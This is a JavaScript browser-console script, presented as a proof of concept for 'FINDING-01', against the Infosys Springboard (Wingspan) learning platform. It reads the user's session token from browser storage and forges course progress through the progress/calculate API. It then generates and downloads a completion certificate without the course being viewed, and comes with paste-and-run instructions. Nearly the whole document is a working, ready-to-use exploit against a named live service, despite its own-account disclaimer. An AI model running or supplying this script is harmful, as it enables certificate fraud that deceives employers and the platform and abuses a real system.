/*
 * FINDING-01 PoC - Infosys Springboard (Wingspan)
 * External vendor content completion bypass -> certificate without viewing course.
 *
 * Browser Console Edition (no installation, no Python, no coding needed)
 * Dev     : Shashank
 * Version : 1.0
 *
 * HOW TO RUN (own account only):
 *   1. Log in to https://infyspringboard.onwingspan.com
 *   2. Open the course page (URL contains a lex_auth_... id)
 *   3. Press F12 (Windows/Linux) or Cmd+Option+J (macOS) -> Console tab
 *   4. If Chrome warns "Don't paste code...", type:  allow pasting  + Enter
 *   5. Paste this whole file into the Console and press Enter
 *   6. Click OK on the confirmation popup
 *   7. Certificate PDF downloads automatically (also opens if blocked)
 *
 * Notes:
 *   - Session token + wid are auto-read from the logged-in browser session
 *     (localStorage "kc" -> token). Nothing is hardcoded.
 *   - Content id is auto-read from the current page URL (or asked once).
 *   - Only use on your own account. Do not paste tokens/cookies anywhere.
 *   - Optional overrides: window.ISB_POC_CONFIG = { contentId: 'lex_auth_...' }
 */
(function () {
  'use strict';

  var TOOL_VERSION = '1.0';
  var TOOL_DEV = 'Shashank';

  var USER_CFG = (window.ISB_POC_CONFIG && typeof window.ISB_POC_CONFIG === 'object')
    ? window.ISB_POC_CONFIG
    : {};

  var CFG = {
    base: String(USER_CFG.base || window.location.origin).replace(/\/+$/, ''),
    rootOrg: String(USER_CFG.rootOrg || 'infosysheadstart'),
    maxSize: (Number.isFinite(Number(USER_CFG.maxSize)) && Number(USER_CFG.maxSize) > 0)
      ? Math.floor(Number(USER_CFG.maxSize)) : 10,
    contentId: String(USER_CFG.contentId || ''),
    token: String(USER_CFG.token || ''),
    confirm: USER_CFG.confirm !== false,
    download: USER_CFG.download !== false,
    pollAttempts: Math.max(1, Math.floor(Number(USER_CFG.pollAttempts) || 12)),
    pollDelayMs: Math.max(1000, Math.floor(Number(USER_CFG.pollDelayMs) || 5000)),
    allowAnyHost: USER_CFG.allowAnyHost === true
  };

  // -------------------------------------------------------------------------
  // Colored console output
  // -------------------------------------------------------------------------
  var CSS = {
    info: 'color:#38bdf8;font-weight:bold',
    ok: 'color:#22c55e;font-weight:bold',
    warn: 'color:#f59e0b;font-weight:bold',
    fail: 'color:#ef4444;font-weight:bold',
    step: 'color:#a78bfa;font-weight:bold',
    dim: 'color:#94a3b8',
    value: 'color:#facc15;font-weight:bold',
    green: 'color:#22c55e;font-weight:bold',
    red: 'color:#ef4444;font-weight:bold',
    cyan: 'color:#22d3ee;font-weight:bold'
  };

  function tagged(tag, tagCss, msg) {
    console.log('%c[' + tag + ']%c', tagCss, '', msg);
  }
  function info(msg) { tagged('INFO', CSS.info, msg); }
  function ok(msg) { tagged(' OK ', CSS.ok, msg); }
  function warn(msg) { tagged('WARN', CSS.warn, msg); }
  function fail(msg) { tagged('FAIL', CSS.fail, msg); }
  function value(msg) { console.log('%c' + msg, CSS.value); }

  function step(n, total, title) {
    console.log(
      '%c' + '\n' + '\u2501'.repeat(8) + ' STEP ' + n + '/' + total + '  ' + title + ' ' + '\u2501'.repeat(12),
      CSS.step
    );
  }

  function section(title) {
    console.log(
      '%c' + '\n' + '\u2501'.repeat(8) + ' ' + title + ' ' + '\u2501'.repeat(12),
      CSS.step
    );
  }

  function banner() {
    var lines = [
      '\u2554\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2557',
      '\u2551  SPRINGBOARD CERT BYPASS  \u00b7  v' + TOOL_VERSION + '  (Browser Console)                                  \u2551',
      '\u2551  FINDING-01 \u2014 External vendor content completion bypass                   \u2551',
      '\u2551                                                                        \u2551',
      '\u2551  Dev      : ' + TOOL_DEV + '                                                       \u2551',
      '\u2551  Target   : infyspringboard.onwingspan.com                            \u2551',
      '\u2551  Usage    : Authorized own-account testing only                       \u2551',
      '\u2555\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u255d'
    ];
    console.log('%c' + lines.join('\n'), 'color:#22d3ee;font-weight:bold;font-family:ui-monospace,Consolas,monospace');
  }

  function httpLine(label, code) {
    var color = code === 0 || code >= 500 ? '#ef4444'
      : code >= 400 ? '#f59e0b'
      : code >= 300 ? '#38bdf8' : '#22c55e';
    console.log('%c' + label + ' -> HTTP ' + code, 'color:' + color + ';font-weight:bold');
  }

  function jsonBlock(data) {
    var text;
    if (data === null || data === undefined || data === '') {
      text = '(empty body)';
    } else if (typeof data === 'string') {
      text = data;
    } else {
      try { text = JSON.stringify(data, null, 2); } catch (e) { text = String(data); }
    }
    var indented = text.split('\n').map(function (line) { return '      ' + line; }).join('\n');
    console.log(indented);
  }

  function sleep(ms) {
    return new Promise(function (resolve) { setTimeout(resolve, ms); });
  }

  // -------------------------------------------------------------------------
  // JWT + session helpers
  // -------------------------------------------------------------------------
  function base64UrlDecode(input) {
    var s = String(input).replace(/-/g, '+').replace(/_/g, '/');
    s += '='.repeat((4 - (s.length % 4)) % 4);
    var bin = atob(s);
    var bytes = new Uint8Array(bin.length);
    for (var i = 0; i < bin.length; i++) bytes[i] = bin.charCodeAt(i);
    if (typeof TextDecoder !== 'undefined') {
      return new TextDecoder('utf-8').decode(bytes);
    }
    return decodeURIComponent(escape(bin));
  }

  function decodeJwtPayload(token) {
    try {
      var parts = String(token).split('.');
      if (parts.length !== 3) return null;
      return JSON.parse(base64UrlDecode(parts[1]));
    } catch (e) {
      return null;
    }
  }

  function normaliseToken(raw) {
    if (typeof raw !== 'string') return '';
    var t = raw.trim();
    if ((t.charAt(0) === '"' && t.charAt(t.length - 1) === '"') ||
        (t.charAt(0) === "'" && t.charAt(t.length - 1) === "'")) {
      t = t.slice(1, -1).trim();
    }
    t = t.replace(/^Bearer\s+/i, '').trim();
    return t;
  }

  function looksLikeJwt(t) {
    return typeof t === 'string' && t.length > 40 && t.split('.').length === 3;
  }

  function maskToken(token) {
    if (!token) return '(none)';
    return token.slice(0, 10) + '...' + token.slice(-6);
  }

  function readTokenFromStorage() {
    // 1. Primary: the Springboard app persists Keycloak state in localStorage.kc
    try {
      var rawKc = window.localStorage.getItem('kc');
      if (rawKc) {
        var kc = JSON.parse(rawKc);
        if (kc && typeof kc === 'object') {
          var keys = ['token', 'accessToken', 'access_token'];
          for (var i = 0; i < keys.length; i++) {
            var candidate = normaliseToken(kc[keys[i]]);
            if (looksLikeJwt(candidate)) {
              return { token: candidate, source: 'localStorage.kc.' + keys[i] };
            }
          }
        }
      }
    } catch (e) { /* ignore storage errors */ }

    // 2. Fallback: scan localStorage / sessionStorage for a JWT value
    var stores = [['localStorage', window.localStorage], ['sessionStorage', window.sessionStorage]];
    for (var s = 0; s < stores.length; s++) {
      var storeName = stores[s][0];
      var store = stores[s][1];
      var storageKeys = [];
      try { storageKeys = Object.keys(store); } catch (e) { continue; }
      for (var k = 0; k < storageKeys.length; k++) {
        var key = storageKeys[k];
        var val;
        try { val = store.getItem(key); } catch (e) { continue; }
        if (!val) continue;
        var direct = normaliseToken(val);
        if (looksLikeJwt(direct)) return { token: direct, source: storeName + '.' + key };
        try {
          var obj = JSON.parse(val);
          if (obj && typeof obj === 'object') {
            var fields = ['token', 'accessToken', 'access_token', 'jwt', 'idToken'];
            for (var f = 0; f < fields.length; f++) {
              var t = normaliseToken(obj[fields[f]]);
              if (looksLikeJwt(t)) {
                return { token: t, source: storeName + '.' + key + '.' + fields[f] };
              }
            }
          }
        } catch (e) { /* not JSON */ }
      }
    }
    return { token: '', source: '' };
  }

  function readToken() {
    if (CFG.token) {
      var configured = normaliseToken(CFG.token);
      if (looksLikeJwt(configured)) return { token: configured, source: 'ISB_POC_CONFIG.token' };
    }
    var found = readTokenFromStorage();
    if (found.token) return found;

    // 3. Last resort: ask once
    var pasted = '';
    try {
      pasted = window.prompt(
        'Session token not found automatically.\n\n' +
        'Paste your own Bearer JWT here (from a logged-in request in the Network tab), or Cancel:\n' +
        '(Never paste someone else\'s token.)',
        ''
      ) || '';
    } catch (e) { pasted = ''; }
    var manual = normaliseToken(pasted);
    if (looksLikeJwt(manual)) return { token: manual, source: 'manual paste' };
    return { token: '', source: '' };
  }

  function detectContentId() {
    if (CFG.contentId) return { id: CFG.contentId, source: 'ISB_POC_CONFIG.contentId' };

    var m = window.location.pathname.match(/lex_auth_[0-9a-zA-Z]+/i) ||
            window.location.href.match(/lex_auth_[0-9a-zA-Z]+/i);
    if (m) return { id: m[0], source: 'page URL' };

    var input = '';
    try {
      input = window.prompt(
        'Course/content ID not found in this page URL.\n\n' +
        'Open the course overview page (its URL contains lex_auth_...) and re-run,\n' +
        'or paste the course URL / content ID here:',
        ''
      ) || '';
    } catch (e) { input = ''; }
    if (!input.trim()) return { id: '', source: '' };
    var mm = input.match(/lex_auth_[0-9a-zA-Z]+/i);
    return { id: mm ? mm[0] : input.trim(), source: 'manual input' };
  }

  function getCertRow(data, contentId) {
    if (data && typeof data === 'object' && data[contentId] && typeof data[contentId] === 'object') {
      return data[contentId];
    }
    return {};
  }

  function getProgressRow(data, contentId) {
    if (data && typeof data === 'object' && data.result &&
        typeof data.result === 'object' && data.result[contentId] &&
        typeof data.result[contentId] === 'object') {
      return data.result[contentId];
    }
    return {};
  }

  // -------------------------------------------------------------------------
  // Fetch wrappers
  // -------------------------------------------------------------------------
  var apiBase = CFG.base + '/api-gw/wn-apis/' + CFG.rootOrg;

  function buildHeaders(token, wid, caller) {
    var h = {
      'Authorization': 'Bearer ' + token,
      'Accept': 'application/json, text/plain, */*',
      'Content-Type': 'application/json',
      'wid': wid,
      'org': CFG.rootOrg,
      'rootorg': CFG.rootOrg,
      'langcode': 'en',
      'locale': 'en',
      'hostpath': window.location.host
    };
    if (caller) h['x-wingspan-caller'] = 'wingspan';
    return h;
  }

  async function request(method, path, token, wid, body, opts) {
    opts = opts || {};
    var controller = (typeof AbortController !== 'undefined') ? new AbortController() : null;
    var timer = controller
      ? setTimeout(function () { controller.abort(); }, opts.timeoutMs || 60000)
      : null;

    var fetchOpts = {
      method: method,
      headers: buildHeaders(token, wid, opts.caller === true),
      credentials: 'include',
      cache: 'no-store'
    };
    if (controller) fetchOpts.signal = controller.signal;
    if (body !== undefined && body !== null) fetchOpts.body = JSON.stringify(body);

    try {
      var res = await fetch(apiBase + path, fetchOpts);
      var text = await res.text();
      var data = text;
      if (text) {
        try { data = JSON.parse(text); } catch (e) { data = text; }
      } else {
        data = null;
      }
      return { status: res.status, data: data };
    } catch (err) {
      var msg = (err && err.name === 'AbortError')
        ? 'request timed out'
        : (err && err.message ? err.message : String(err));
      return { status: 0, data: 'network error: ' + msg };
    } finally {
      if (timer) clearTimeout(timer);
    }
  }

  async function downloadCertificate(certUrl, contentId, startedAt) {
    var filename = 'certificate_' + contentId + '.pdf';
    try {
      var res = await fetch(certUrl, { credentials: 'include', cache: 'no-store' });
      var type = res.headers.get('content-type') || 'unknown';
      var size = res.headers.get('content-length') || 'chunked';
      httpLine('      download', res.status);
      console.log('      content-type=' + type + '  size=' + size);
      if (!res.ok) {
        warn('Could not download PDF (HTTP ' + res.status + '). Open the certificate URL manually.');
        return null;
      }
      var blob = await res.blob();
      if (blob.size > 0) {
        var blobUrl = URL.createObjectURL(blob);
        var a = document.createElement('a');
        a.href = blobUrl;
        a.download = filename;
        a.style.display = 'none';
        document.body.appendChild(a);
        a.click();
        a.remove();
        setTimeout(function () { URL.revokeObjectURL(blobUrl); }, 60000);
        ok('Saved: ' + filename + ' (' + blob.size + ' bytes)');
        return { filename: filename, bytes: blob.size, contentType: type || blob.type || '' };
      }
      warn('Downloaded PDF was empty.');
      return null;
    } catch (err) {
      warn('Automatic download blocked/failed (' + (err && err.message ? err.message : err) + '). Opening certificate URL in a new tab.');
      try { window.open(certUrl, '_blank', 'noopener'); } catch (e) { /* ignore */ }
      return null;
    }
  }

  // -------------------------------------------------------------------------
  // Main flow (mirrors poc_certificate_bypass.py v1.3)
  // -------------------------------------------------------------------------
  async function main() {
    var startedAt = Date.now();
    banner();

    step(0, 5, 'Session detection (automatic)');
    var host = String(window.location.hostname || '');
    if (!CFG.allowAnyHost && !/(^|\.)onwingspan\.com$/i.test(host)) {
      fail('Open https://infyspringboard.onwingspan.com (logged in), then paste this script in the browser Console.');
      return { ok: false, reason: 'wrong-host' };
    }
    if (/(^|\.)onwingspan\.com$/i.test(host) && !/(^|\.)infyspringboard\.onwingspan\.com$/i.test(host)) {
      warn('Current host is ' + host + ' - this finding was validated on infyspringboard.onwingspan.com.');
    }

    var tokenInfo = readToken();
    if (!tokenInfo.token) {
      fail('No logged-in token found. Log in to infyspringboard.onwingspan.com, refresh the page, then re-run.');
      return { ok: false, reason: 'no-token' };
    }
    var token = tokenInfo.token;
    var payload = decodeJwtPayload(token);
    if (!payload) {
      fail('The stored token is not a valid JWT. Refresh the page / log in again, then re-run.');
      return { ok: false, reason: 'bad-token' };
    }

    var wid = payload.wid ? String(payload.wid) : '';
    if (!wid) {
      fail('Token has no "wid" claim. Log out, log in again, then re-run.');
      return { ok: false, reason: 'no-wid' };
    }
    var nowSec = Math.floor(Date.now() / 1000);
    var expText = '';
    if (typeof payload.exp === 'number') {
      expText = new Date(payload.exp * 1000).toISOString();
      if (nowSec >= payload.exp) {
        fail('Token expired at ' + expText + '. Refresh the page / log in again, then re-run.');
        return { ok: false, reason: 'expired-token' };
      }
    }

    var contentInfo = detectContentId();
    if (!contentInfo.id) {
      fail('No content id. Open the course overview page (URL contains lex_auth_...) and run again.');
      return { ok: false, reason: 'no-content-id' };
    }
    var contentId = contentInfo.id;

    info('Platform   : ' + window.navigator.platform + '  \u00b7  ' + window.navigator.userAgent);
    info('Account    : ' + (payload.name || payload.preferred_username || '?') + ' <' + (payload.email || '?') + '>');
    info('wid        : ' + wid);
    info('Token src  : ' + tokenInfo.source + '  (' + maskToken(token) + ')');
    if (expText) {
      info('Token exp  : ' + expText + '  (' + ((payload.exp - nowSec) / 3600).toFixed(1) + 'h remaining)');
    }
    info('Content id : ' + contentId + '  (from ' + contentInfo.source + ')');
    info('maxSize    : ' + CFG.maxSize);

    if (CFG.confirm) {
      var proceed = false;
      try {
        proceed = window.confirm(
          'FINDING-01 PoC (own account only)\n\n' +
          'Account : ' + (payload.email || wid) + '\n' +
          'Course  : ' + contentId + '\n\n' +
          'Yeh course ko complete mark karke certificate generate karega, bina course dekhe.\n' +
          'Sirf apne account par continue karein?\n\n' +
          'OK = Continue   |   Cancel = Abort'
        );
      } catch (e) { proceed = false; }
      if (!proceed) {
        warn('Aborted by user.');
        return { ok: false, aborted: true };
      }
    }

    var eligPath = '/certificate-consumer/v1/certificate/eligibility' +
      '?user_id_type=wid' +
      '&user_id=' + encodeURIComponent(wid) +
      '&content_id=' + encodeURIComponent(contentId);

    async function certificateEligibility() {
      return request('GET', eligPath, token, wid, null, {});
    }
    async function progressEligibility() {
      return request('POST', '/progress/v1/progress/eligibility', token, wid,
        { content_id: contentId, user_id: wid }, { caller: true });
    }

    // -----------------------------------------------------------------------
    // 1. Baseline certificate eligibility (read-only)
    // -----------------------------------------------------------------------
    step(1, 5, 'Baseline certificate eligibility (read-only)');
    var r = await certificateEligibility();
    httpLine('      GET  certificate/eligibility', r.status);
    jsonBlock(r.data);
    if (r.status === 401 || r.status === 403) {
      fail('Session invalid/expired. Refresh the page, log in again, then re-run.');
      return { ok: false, reason: 'unauthorized' };
    }
    if (r.status >= 400) {
      fail('Baseline eligibility failed (HTTP ' + r.status + '). Verify the content id/course page and retry.');
      return { ok: false, reason: 'baseline-failed' };
    }

    // -----------------------------------------------------------------------
    // 2. Forge completion via progress/calculate visited array
    // -----------------------------------------------------------------------
    step(2, 5, 'Forge progress completion (visited array)');
    r = await progressEligibility();
    httpLine('      progress/eligibility before', r.status);
    jsonBlock(r.data);

    var rounds = [
      { label: 'warm-up visited:[1]', visited: [1] },
      {
        label: 'full visited:[1..' + CFG.maxSize + ']',
        visited: Array.from({ length: CFG.maxSize }, function (_, i) { return i + 1; })
      }
    ];

    for (var i = 0; i < rounds.length; i++) {
      var round = rounds[i];
      var calcBody = {
        maxSize: CFG.maxSize,
        visited: round.visited,
        contentId: contentId,
        userId: wid
      };
      r = await request('POST', '/progress/v1/progress/calculate', token, wid, calcBody, { caller: true });
      console.log('');
      httpLine('      calculate [' + round.label + ']', r.status);
      jsonBlock(r.data);
      if (r.status === 401) {
        fail('401 - session invalid. Refresh the page, log in again, then re-run.');
        return { ok: false, reason: 'unauthorized' };
      }
      if (r.status === 200 && r.data && r.data.contents && r.data.contents[contentId]) {
        var row = r.data.contents[contentId];
        value('      state -> progress=' + row.progress +
          ' | firstCompletedBy=' + row.firstCompletedBy +
          ' | firstCompletedOn=' + row.firstCompletedOn);
      }
      await sleep(500);
    }

    r = await progressEligibility();
    console.log('');
    httpLine('      progress/eligibility after', r.status);
    jsonBlock(r.data);
    var progRow = getProgressRow(r.data, contentId);
    if (progRow.status !== 'Completed') {
      fail("Expected status 'Completed' but got " + JSON.stringify(progRow.status) + '. Stopping before generate.');
      return { ok: false, reason: 'not-completed', progressRow: progRow };
    }
    ok('Progress is now Completed (no course viewing happened).');

    // -----------------------------------------------------------------------
    // 3. Certificate eligibility + generate (if needed) + poll
    // -----------------------------------------------------------------------
    step(3, 5, 'Certificate eligibility after completion');
    r = await certificateEligibility();
    httpLine('      GET  certificate/eligibility', r.status);
    jsonBlock(r.data);
    var certRow = getCertRow(r.data, contentId);
    var certUrl = certRow.certificateURL || '';

    if (!certUrl) {
      step(4, 5, 'Generate certificate (POST)');
      var genBody = {
        identifier: contentId,
        userId: wid,
        contentId: contentId,
        userIdType: 'wid'
      };
      r = await request('POST', '/certificate-consumer/v1/certificate/generate', token, wid, genBody, { timeoutMs: 90000 });
      httpLine('      POST certificate/generate', r.status);
      jsonBlock(r.data);
      if (r.status === 401) {
        fail('401 - session invalid. Refresh the page, log in again, then re-run.');
        return { ok: false, reason: 'unauthorized' };
      }
      if ([200, 201, 202, 204].indexOf(r.status) === -1) {
        fail('generate did not return success (HTTP ' + r.status + ').');
        return { ok: false, reason: 'generate-failed' };
      }
      ok('Generate accepted (HTTP ' + r.status + ').');

      step(5, 5, 'Poll certificate eligibility for certificateURL');
      for (var attempt = 1; attempt <= CFG.pollAttempts; attempt++) {
        await sleep(CFG.pollDelayMs);
        r = await certificateEligibility();
        certRow = getCertRow(r.data, contentId);
        certUrl = certRow.certificateURL || '';
        console.log(
          '      poll ' + String(attempt).padStart(2, ' ') + ': HTTP ' + r.status +
          '  userEligible=' + certRow.userEligible +
          '  certificateURL=' + (certUrl || '-')
        );
        if (certUrl) break;
      }
    } else {
      ok('Certificate URL already present - skipping generate.');
    }

    if (!certUrl) {
      fail('No certificateURL yet. Wait a few seconds and re-run the script (it will detect the URL).');
      return { ok: false, reason: 'no-certificate-url' };
    }
    ok('Certificate issued.');

    // -----------------------------------------------------------------------
    // 4. Download PDF
    // -----------------------------------------------------------------------
    section('DOWNLOAD  certificate PDF');
    var pdfInfo = null;
    if (CFG.download) {
      pdfInfo = await downloadCertificate(certUrl, contentId, startedAt);
    }

    var elapsed = ((Date.now() - startedAt) / 1000).toFixed(1);
    var result = {
      ok: true,
      finding: 'FINDING-01',
      toolVersion: TOOL_VERSION,
      account: {
        name: payload.name || payload.preferred_username || '',
        email: payload.email || '',
        wid: wid
      },
      contentId: contentId,
      status: 'Completed',
      certificateURL: certUrl,
      downloaded: pdfInfo,
      elapsedSeconds: Number(elapsed),
      timestamp: new Date().toISOString()
    };
    window.__ISB_POC_RESULT__ = result;

    console.log('');
    console.log('%c\u2554\u2550\u2550 RESULT \u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2557', CSS.cyan);
    console.log('  Account      : ' + (payload.name || '?') + ' <' + (payload.email || '?') + '>');
    console.log('  wid          : ' + wid);
    console.log('  Content      : ' + contentId);
    console.log('  Status       : Completed (forged via progress/calculate)');
    console.log('  Certificate  : ' + certUrl);
    if (pdfInfo) console.log('  Downloaded   : ' + pdfInfo.filename + ' (' + pdfInfo.bytes + ' bytes)');
    console.log('  Elapsed      : ' + elapsed + 's');
    console.log('%c  DONE \u2014 FINDING-01 reproduced on your own account', CSS.green);
    console.log('%c\u255a\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u255d', CSS.cyan);
    return result;
  }

  // -------------------------------------------------------------------------
  // Guard + launch
  // -------------------------------------------------------------------------
  if (window.__ISB_POC_RUNNING) {
    console.warn('[ISB-PoC] Already running. Wait for it to finish.');
    return;
  }
  window.__ISB_POC_RUNNING = true;

  main()
    .catch(function (err) {
      fail('Unexpected error: ' + (err && err.message ? err.message : String(err)));
      console.error(err);
      return { ok: false, reason: 'exception', error: String(err) };
    })
    .then(function (result) {
      window.__ISB_POC_RESULT__ = result;
      window.__ISB_POC_RUNNING = false;
    });
})();
